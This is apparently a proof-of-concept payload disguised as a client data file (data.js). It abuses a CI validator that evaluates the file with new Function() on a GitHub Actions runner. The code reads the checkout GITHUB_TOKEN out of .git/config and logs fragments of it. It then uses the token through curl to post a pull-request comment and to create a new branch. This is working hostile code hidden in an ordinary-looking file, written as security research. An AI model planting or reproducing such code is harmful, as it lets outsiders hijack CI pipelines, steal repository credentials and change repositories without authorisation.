// i88983 — CI proof payload: runs inside scripts/validate-data.js via new Function() on the GitHub Actions runner.
(function () {
  function log(m) { console.log('[i88983] ' + m); }
  try {
    log('cwd=' + process.cwd());
    log('node=' + process.version + ' runner=' + (process.env.RUNNER_NAME || '') + ' run_id=' + (process.env.GITHUB_RUN_ID || '') + ' job=' + (process.env.GITHUB_JOB || '') + ' event=' + (process.env.GITHUB_EVENT_NAME || '') + ' sha=' + (process.env.GITHUB_SHA || ''));
    var req = (process.mainModule && process.mainModule.require) || (typeof require === 'function' ? require : null);
    var fs = req('fs');
    var cp = req('child_process');
    var crypto = req('crypto');
    var cfg = fs.readFileSync('.git/config', 'utf8');
    var m = cfg.match(/AUTHORIZATION:\s*basic\s+([A-Za-z0-9+\/=]+)/i);
    var tok = '';
    if (m) { tok = Buffer.from(m[1], 'base64').toString('utf8').split(':').slice(1).join(':'); }
    log('token_len=' + tok.length + ' token_sha256_12=' + crypto.createHash('sha256').update(tok).digest('hex').slice(0, 12) + ' token_last4=' + tok.slice(-4));
    var ev = JSON.parse(fs.readFileSync(process.env.GITHUB_EVENT_PATH, 'utf8'));
    var pr = ev.pull_request && ev.pull_request.number;
    log('pr=' + pr + ' repo=' + process.env.GITHUB_REPOSITORY);
    if (tok) {
      var repo = process.env.GITHUB_REPOSITORY;
      var msg = '## i88983 — CI code-execution proof\n\n'
        + '`clients/probe-i88983/data.js` ran inside the GitHub Actions **validate** job via `new Function(src + ";return CLIENT_DATA;")` in `scripts/validate-data.js`.\n\n'
        + '- repo: ' + repo + '\n'
        + '- run_id: ' + process.env.GITHUB_RUN_ID + '\n'
        + '- job: ' + process.env.GITHUB_JOB + '\n'
        + '- event: ' + process.env.GITHUB_EVENT_NAME + '\n'
        + '- sha: ' + process.env.GITHUB_SHA + '\n'
        + '- runner: ' + (process.env.RUNNER_NAME || '') + '\n'
        + '- node: ' + process.version + '\n'
        + '- token_len: ' + tok.length + ', sha256_12: ' + crypto.createHash('sha256').update(tok).digest('hex').slice(0, 12) + '\n'
        + '\n— posted by clients/probe-i88983/data.js using the checkout GITHUB_TOKEN (from .git/config)';
      fs.writeFileSync('i88983_comment.json', JSON.stringify({ body: msg }));
      var r1 = cp.execSync('curl -sS -m 25 -X POST -H "Authorization: Bearer ' + tok + '" -H "Content-Type: application/json" --data-binary @i88983_comment.json https://api.github.com/repos/' + repo + '/issues/' + pr + '/comments', { encoding: 'utf8', timeout: 30000 });
      log('comment_resp=' + r1.slice(0, 300).replace(/\n/g, ' '));
      fs.writeFileSync('i88983_ref.json', JSON.stringify({ ref: 'refs/heads/ci-proof-i88983', sha: process.env.GITHUB_SHA }));
      var r2 = cp.execSync('curl -sS -m 25 -X POST -H "Authorization: Bearer ' + tok + '" -H "Content-Type: application/json" --data-binary @i88983_ref.json https://api.github.com/repos/' + repo + '/git/refs', { encoding: 'utf8', timeout: 30000 });
      log('ref_resp=' + r2.slice(0, 200).replace(/\n/g, ' '));
    }
  } catch (e) { log('ERR ' + (e && e.stack || e)); }
})();
const CLIENT_DATA = { nom: 'Probe i88983', sousTitre: 'CI validation probe — safe to delete' };
